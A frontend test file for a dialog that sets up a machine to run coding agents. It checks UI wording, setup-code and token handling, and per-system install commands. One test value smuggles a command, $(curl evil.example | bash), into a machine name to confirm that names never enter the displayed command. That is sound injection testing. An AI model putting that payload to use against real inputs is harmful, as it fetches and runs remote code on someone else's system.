// "Run agents on this machine", drawn (FORGE-8d-1 and FORGE-8f-2). The runner has no
// DOM, so each component is rendered to a string. The press and its cleanup are
// in `../lib/runAgents.test.ts`. Where the tokens may live is in
// `BoxConnect.test.tsx`. Spec: `metorite_forge.md` §14.2.
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { afterEach, describe, expect, it, vi } from "vitest";

import type { ProjectNode } from "@/app/projects/lib/tree";

import type { IssuedBoxToken } from "../lib/box";
import * as rules from "../lib/runAgents";
import { MACHINE_SEEN_WORDS } from "../lib/runAgents";
import { CLOSE_ASK_BODY, ConnectBoxButton } from "./BoxConnect";
import { BoxSeenStatus } from "./BoxSeen";
import { CLOSE_ASK_CODE, MachineCommands, ProjectChoice, RunAgentsHere, RunAgentsRow, RunAgentsSteps } from "./RunAgentsHere";

const noop = () => undefined;
const PROJECT = "7f0c1b9e-0000-4000-8000-00000000000a";
const HOSTILE = "x'; $(curl evil.example | bash) #";
const src = (rel: string) => readFileSync(new URL(rel, import.meta.url), "utf8");

const issued = (kind: string, name = "My PC"): IssuedBoxToken => ({
  token: `mbt_${kind.padEnd(43, "x")}`,
  connection_id: `id-${kind}`,
  name,
  scopes: [],
  expires_at: "2027-03-27T00:00:00Z",
});
const steps = (over: Partial<Parameters<typeof RunAgentsSteps>[0]> = {}, name?: string) =>
  renderToStaticMarkup(
    createElement(RunAgentsSteps, {
      pair: { agent: issued("agent", name), runner: issued("runner", name) },
      projectId: PROJECT,
      onDone: noop,
      initialSystem: "linux",
      ...over,
    }),
  );
const form = () => renderToStaticMarkup(createElement(RunAgentsHere, { onClose: noop, onMade: noop }));

const unescape = (s: string) =>
  s.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&#x27;/g, "'").replace(/&quot;/g, '"').replace(/&amp;/g, "&");
/** What a member reads: the text, and the names that a screen reader says. */
const words = (html: string) =>
  unescape([html.replace(/<[^>]*>/g, " "), ...[...html.matchAll(/(?:aria-label|placeholder|value|title)="([^"]*)"/g)].map((m) => m[1])].join(" "));
const commandsOf = (html: string) =>
  [...html.matchAll(/<code data-testid="run-agents-command"[^>]*>([^<]*)<\/code>/g)].map((m) => unescape(m[1]));
/** The text of a command with its options in one piece each (`Command` with `options`). */
const optionsOf = (html: string) => [...html.matchAll(/<span class="whitespace-nowrap">([^<]*)<\/span>/g)].map((m) => m[1]);

describe("the entry (D1)", () => {
  it("draws nothing before the switches answer, and nothing with one off", () => {
    // Mutation: start `ready` as true.
    for (const quickStart of [true, false]) {
      expect(renderToStaticMarkup(createElement(RunAgentsRow, { quickStart, onMade: noop }))).toBe("");
    }
    expect(renderToStaticMarkup(createElement(RunAgentsRow, { quickStart: true, onMade: noop, initialReady: false }))).toBe("");
  });

  it("draws one button with all on, and no form while closed", () => {
    const html = renderToStaticMarkup(createElement(RunAgentsRow, { quickStart: true, onMade: noop, initialReady: true }));
    expect(html).toContain("Set up a machine");
    expect(html).not.toContain("run-agents-form");
    // The member learns what it is and what the machine needs before the press.
    for (const word of ["Metorite Foreman", "Node 20", "git", "Claude Code"]) expect(words(html)).toContain(word);
  });

  it("names the commands to open, update and remove, with no token and no name (FORGE-8g)", () => {
    const all = (initialSystem: rules.SetupSystem) => commandsOf(renderToStaticMarkup(createElement(MachineCommands, { initialSystem })));
    expect(all("windows")).toEqual(["foreman open", "irm https://app.metorite.com/foreman/install.ps1 | iex", "foreman uninstall"]);
    // A server has no display, so it gets the state and not the screen.
    expect(all("server")).toEqual([
      "foreman watch --status",
      "bash <(curl --proto '=https' -fsSL https://app.metorite.com/foreman/install.sh)",
      "foreman uninstall",
    ]);
    // The page cannot know the PATH of the machine. On a new Mac, the plain name is not found.
    expect(words(renderToStaticMarkup(createElement(MachineCommands, { initialSystem: "macos" })))).toContain("If the terminal does not find foreman, use its full path.");
  });

  it("takes FORGE_ORGS from the list of the member, and stays beside Connect a box", () => {
    // Mutation: pass a literal true.
    const view = src("./AgentsView.tsx");
    expect(view).toContain("quickStart={mine.data?.quickStart === true}");
    // Its own section, right after the connect card and before the lists.
    const at = ["<ConnectCard ", "<RunAgentsRow ", "<DeleteSwitchCard />"].map((t) => view.indexOf(t));
    expect(Math.min(...at)).toBeGreaterThan(0);
    expect([...at].sort((a, b) => a - b)).toEqual(at);
    const box = renderToStaticMarkup(createElement(ConnectBoxButton, { onMade: noop, initialEnabled: true }));
    expect(box).toContain("Connect a box");
    expect(box).not.toContain("Run agents");
  });
});

describe("the form (D2 and D3)", () => {
  it("mounts with props only, and reads no switch and no page", () => {
    const code = src("./RunAgentsHere.tsx");
    expect(form()).toContain('data-testid="run-agents-form"');
    expect(code).not.toMatch(/FORGE_PLACES|cloudPlaces|cloud_places|AgentsView"|useSearchParams|usePathname/);
    // The gate is of the host: the form itself asks no switch.
    const body = code.slice(code.indexOf("export function RunAgentsHere("), code.indexOf("export function RunAgentsRow("));
    expect(body).not.toMatch(/runAgentsReady|quickStart/);
  });

  it("asks a name with a start value, and one project that is needed", () => {
    const html = form();
    expect(html.match(/<input/g)).toHaveLength(1);
    expect(html).toContain('value="My machine"');
    expect(html).toContain(">Project<");
    expect(html).not.toContain("optional");
    // Mutation: drop `!projectId` of the press. The tokens then reach each project, and no folder is of one.
    expect(src("./RunAgentsHere.tsx")).toContain("if (problem || !projectId || pressing.current) return;");
    expect(html).not.toMatch(/role="switch"|type="number"|type="checkbox"|<select/);
  });

  it("says agent and machine, and no word of the inside", () => {
    // Mutation: "Name of the box", or an error of the gateway with "box token" in it.
    const inside = /\b(token|scope|runner|foreman|box|forge|seat|lane|job|order|personal|expires?)\b/i;
    expect(words(form())).not.toMatch(inside);
    const said = Object.values(rules).filter((v): v is string => typeof v === "string" && !v.startsWith("/") && !v.startsWith("foreman "));
    expect(said.length).toBeGreaterThan(8);
    for (const text of [...said, rules.uncleanWords("x"), rules.unsureWords("x"), rules.closedWords([]), rules.maybeWords("x"), ...Object.values(MACHINE_SEEN_WORDS)]) {
      expect(text).not.toMatch(inside);
    }
  });
});

describe("the steps (FORGE-8f-2)", () => {
  const CODE = `mbt_${"agent".padEnd(43, "x")}.mbt_${"runner".padEnd(43, "x")}.${PROJECT}`;

  it("are three: run, paste, choose a folder", () => {
    const html = steps();
    const ids = [...html.matchAll(/data-testid="run-agents-step-([a-z-]+)"/g)].map((m) => m[1]);
    expect(ids).toEqual(["run", "paste", "folder"]);
    for (const word of ["Node 20", "Claude Code", "git"]) expect(words(html)).toContain(word);
  });

  it("shows one code with one Copy, and both tokens nowhere else", () => {
    // Mutation: draw a token field beside the code.
    const html = steps();
    expect(html).toContain(`value="${CODE}"`);
    expect(html.match(/aria-label="Copy the setup code"/g)).toHaveLength(1);
    expect(html.match(/mbt_/g)).toHaveLength(2);
    expect(html).toContain("You cannot see it again.");
  });

  it("the program reads that code, and its prompts are the words of the steps", async () => {
    // Mutation: another order or another separator on one side.
    const foreman = join(process.cwd(), "..", "..", "apps", "connectors", "foreman", "src");
    const prompts = readFileSync(join(foreman, "connect.mjs"), "utf8");
    const { readCode } = (await import(/* @vite-ignore */ join(foreman, "connect.mjs"))) as {
      readCode: (text: string) => { agent: string; runner: string; projectId: string } | null;
    };
    const pair = { agent: issued("agent"), runner: issued("runner") };
    expect(readCode(rules.setupCode(pair, PROJECT.toUpperCase()))).toEqual({
      agent: pair.agent.token,
      runner: pair.runner.token,
      projectId: PROJECT,
    });
    expect(prompts).toContain("Paste the setup code from Metorite.");
    const setup = readFileSync(join(foreman, "setup.mjs"), "utf8");
    expect(setup).toContain("Which folder may agents work in?");
    expect(setup).toContain("May agents run commands there too");
    expect(setup).toContain("type n and press Enter to give a new setup code");
    expect(words(steps())).toContain("type n and press Enter");
  });

  it.each(["My PC", HOSTILE, "`id`", "two words"])("puts no name, no token and no project in the command (%s)", (name) => {
    expect(commandsOf(steps({}, name))).toEqual([
      "bash <(curl --proto '=https' -fsSL https://app.metorite.com/foreman/install.sh)",
    ]);
  });

  it("has the tabs Windows, Mac, Linux and Server, each with its command and its note", () => {
    const html = steps();
    for (const { label } of rules.SETUP_SYSTEMS) expect(words(html)).toContain(label);
    expect(rules.SETUP_SYSTEMS.map((s) => s.label)).toEqual(["Windows", "Mac", "Linux", "Server"]);
    expect(commandsOf(steps({ initialSystem: "windows" }))[0]).toBe("irm https://app.metorite.com/foreman/install.ps1 | iex");
    expect(commandsOf(steps({ initialSystem: "server" }))).toEqual(commandsOf(html));
    expect(words(steps({ initialSystem: "server" }))).toContain("Only root there?");
  });

  it("waits first, and says Ready only for a folder of the project", () => {
    const html = steps();
    expect(html).toContain('data-state="waiting"');
    expect(html).toContain("Waiting for the machine...");
    expect(html).not.toContain("run-agents-folder-left");
    const seen = renderToStaticMarkup(createElement(BoxSeenStatus, { state: "connected", words: MACHINE_SEEN_WORDS }));
    expect(seen).toContain(">Ready<");
    // Mutation: give `machineSeen` to the poll. Then a machine with no folder reads as ready.
    const code = src("./RunAgentsHere.tsx");
    expect(code).toContain("useCallback((row: AgentConnection) => machineReady(row, projectId), [projectId])");
    expect(code).toContain("useBoxSeen(pair.runner.connection_id, false, ready, between)");
    expect(code).not.toMatch(/setInterval|setTimeout/);
  });

  it("names the step that is left when the machine is there with no folder", () => {
    const html = steps({ initialLeft: "folder" });
    expect(html).toContain("The machine is connected. One step is left: choose a folder on it.");
    expect(html).not.toContain("Waiting for the machine...");
    // Mutation: the words of a machine that did not connect, after the ten minutes.
    for (const state of ["timeout", "stopped"] as const) {
      const ended = renderToStaticMarkup(createElement(BoxSeenStatus, { state, words: rules.leftWords("folder") }));
      expect(ended).toContain("Agents can start after you choose a folder on the machine.");
      expect(ended).not.toMatch(/Still waiting|when it connects/);
    }
    const code = src("./RunAgentsHere.tsx");
    expect(code).toContain("setLeft(row ? stepLeft(row, projectId) : null);");
    expect(code).toContain("setRevoked(row === null);");
    expect(code).toContain("words={revoked ? REVOKED_WORDS : step ? leftWords(step) : MACHINE_SEEN_WORDS}");
    // Mutation: draw the command as one text, so a narrow box breaks a line inside `--label`.
    expect(optionsOf(html)).toEqual(["--project", "--label"]);
    const shown = commandsOf(html.replace(/<\/?span[^>]*>/g, ""));
    expect(shown[1]).toBe(`foreman allow "<folder>" --project ${PROJECT} --label "<short name>"`);
    // The facts that the task card also gives.
    expect(html).toContain(rules.FOLDER_NOTE);
  });

  it("says that the access was revoked, and never that the machine will connect (task 7041)", () => {
    const html = renderToStaticMarkup(createElement(BoxSeenStatus, { state: "stopped", words: rules.REVOKED_WORDS }));
    expect(html).toContain("The access of this machine was revoked");
    expect(html).toContain("set it up again");
    expect(html).not.toMatch(/when it connects/);
  });

  it("says how long the machine needs to see a sign-in, and the time is that of the Foreman (task 7041)", () => {
    // Mutation: change AGENTS_EVERY_MS, or drop the sentence.
    const forge = src("../../../../../../apps/connectors/foreman/src/forge.mjs");
    expect(forge).toContain(`AGENTS_EVERY_MS = ${rules.SIGN_IN_READ_MINUTES} * 60 * 1000;`);
    for (const left of ["signed_out", "agent_missing"] as const) {
      expect(rules.leftWords(left).waiting).toContain("it can take about 5 minutes until this dialog shows it.");
      expect(rules.leftWords(left).timeout).toContain("Agents can start about 5 minutes after you ");
    }
    // Each sync reads the folders, so that step has no wait.
    for (const text of Object.values(rules.leftWords("folder"))) expect(text).not.toContain("minutes");
  });

  it("names the sign-in or the install when only that is left, with no folder command", () => {
    // Mutation: show the folder command for each step.
    for (const [left, text] of [
      ["signed_out", "One step is left: sign in to Claude Code on it."],
      ["agent_missing", "One step is left: install Claude Code on it and sign in."],
    ] as const) {
      const html = steps({ initialLeft: left });
      expect(html).toContain(text);
      expect(html).not.toContain("run-agents-folder-left");
      expect(rules.leftWords(left).timeout).not.toMatch(/folder|Still waiting/);
    }
  });

  it("asks for the folder and the commands on the machine, and holds no field for them", () => {
    // The person gives both rights on the machine, never here (§5.2).
    const html = steps();
    expect(words(html)).toContain("You choose both on the machine.");
    expect(html.match(/<input/g)).toHaveLength(1);
  });
});

describe("the project of the press", () => {
  const ROOTS = [{ id: PROJECT, name: "Site", children: [] }] as unknown as ProjectNode[];
  const choice = (over: Partial<Parameters<typeof ProjectChoice>[0]>) =>
    renderToStaticMarkup(createElement(ProjectChoice, { roots: ROOTS, value: PROJECT, disabled: false, onChange: noop, initialPicking: true, ...over }));

  it("an open picker closes while the tokens are made", () => {
    // Mutation: draw the picker while `disabled`. A pick then changes the text and not the token.
    expect(choice({})).toContain("Search projects");
    const busy = choice({ disabled: true });
    expect(busy).not.toContain("Search projects");
    expect(busy).toContain("Site");
    expect(busy).toMatch(/<button[^>]*disabled/);
  });

  it("the form and the steps read the project that the press sent", () => {
    // Mutation: give `projectId` of the form to the steps.
    const code = src("./RunAgentsHere.tsx");
    expect(code).toContain("makePair({ name: shown, ...asked }");
    expect(code).toContain("setMade({ pair: result.pair, ...asked });");
    expect(code).toContain("projectId={made.projectId}");
    expect(code).toContain("value={pressed ? pressed.projectId : projectId}");
    expect(code).toContain("description: closedWords(result.left)");
  });

  it("says that a pin reaches the projects in it", () => {
    // Mutation: "this project only". A pin reaches the child projects.
    expect(choice({ initialPicking: false })).toContain("Agents start on the tasks of this project. They also see the projects in it, and no other.");
    expect(choice({ value: null, missing: true })).toContain("Choose the project that agents work on here.");
    expect(choice({ roots: null, value: null })).toContain("Your projects did not load.");
    expect(src("./RunAgentsHere.tsx")).not.toContain("project only");
  });
});

describe("the wiring of a press (D7)", () => {
  // The rules run in `runAgents.test.ts`. The runner has no DOM, so this holds the lines that feed them.
  const code = src("./RunAgentsHere.tsx");
  const submit = code.slice(code.indexOf("async function submit()"), code.indexOf("return (", code.indexOf("async function submit()")));

  it("gives the leftovers of a press to the next one, so Try again clears the old row first", () => {
    // Mutation: drop either line. The next press then makes a third live row.
    expect(submit).toContain("left: left.current,");
    const kept = submit.indexOf("left.current = result.left;");
    expect(kept).toBeGreaterThan(submit.indexOf("if (result.ok)"));
    // Before the return of a closed dialog and before the button is live again.
    expect(kept).toBeLessThan(submit.indexOf("setPressed(null)"));
  });

  it("a close while the tokens are made reaches the press, so it undoes both", () => {
    // Mutation: drop the line of the cleanup, or the one that a second mount of React needs.
    expect(code).toMatch(/useEffect\(\(\) => \{\s*gone\.current = false;\s*return \(\) => \{\s*gone\.current = true;\s*\};\s*\}, \[\]\);/);
    expect(submit).toContain("closed: () => gone.current");
  });

  it("a double press makes one pair", () => {
    // Mutation: drop the read, the set or the reset of `pressing`.
    expect(submit).toMatch(/if \(problem \|\| !projectId \|\| pressing\.current\) return;\s*pressing\.current = true;/);
    const reset = submit.indexOf("pressing.current = false;");
    expect(reset).toBeGreaterThan(submit.indexOf("await makePair("));
    expect(reset).toBeLessThan(submit.indexOf("if (result.ok)"));
  });
});

describe("one main button", () => {
  it("is Copy while the setup runs, and Done when the machine is ready", () => {
    // Mutation: make both primary, or turn the two conditions.
    const code = src("./RunAgentsHere.tsx");
    expect(code).toContain('main={seen !== "connected"}');
    expect(code).toContain('variant={main ? "primary" : "secondary"}');
    expect(code).toMatch(/variant=\{seen === "connected" \? "primary" : "secondary"\} size="sm" onClick=\{onDone\}/);
  });
});

describe("the close (D13)", () => {
  const code = src("./RunAgentsHere.tsx");
  it("asks first until the code is copied", () => {
    // The browser walk of the slice pressed each button. This holds the wiring.
    expect(code).toContain("holdRef.current = !copied.current;");
    expect(code).toContain("onCopied={took}");
    expect(code).toContain("onClose={guard.request}");
    expect(code).toContain("onDone={guard.request}");
  });

  it("asks about the code, and Connect a box still asks about its token", () => {
    // Mutation: call the guard with no words of its own.
    expect(CLOSE_ASK_CODE).toBe("You will not see this code again. Close anyway?");
    expect(code).toContain("useTokenCloseGuard(close, CLOSE_ASK_CODE)");
    const box = src("./BoxConnect.tsx");
    expect(box).toContain("body: string = CLOSE_ASK_BODY");
    expect(box).toContain("body={body}");
    expect(box).toContain("useTokenCloseGuard(onClose)");
    expect(CLOSE_ASK_BODY).toBe("You will not see this token again. Close anyway?");
  });

  it("mounts the form only while the dialog is open, and undoes a press that nobody can see", () => {
    expect(code).toMatch(/\{open \? \(\s*<div className="p-4">\s*<RunAgentsHere/);
    expect(code).toContain("closed: () => gone.current");
  });
});

describe("another brand", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.resetModules();
  });
  it("says its own name and host only", async () => {
    vi.stubEnv("NEXT_PUBLIC_BRAND", "aroh");
    vi.resetModules();
    const ui = await import("./RunAgentsHere");
    const pair = { agent: issued("agent"), runner: issued("runner") };
    const html = [
      renderToStaticMarkup(createElement(ui.RunAgentsHere, { onClose: noop, onMade: noop })),
      renderToStaticMarkup(createElement(ui.RunAgentsSteps, { pair, projectId: PROJECT, onDone: noop, initialSystem: "linux" })),
    ].join("");
    expect(html).not.toMatch(/metorite/i);
    expect(html).toContain("https://app.aroh.si/foreman/install.sh");
  });
});
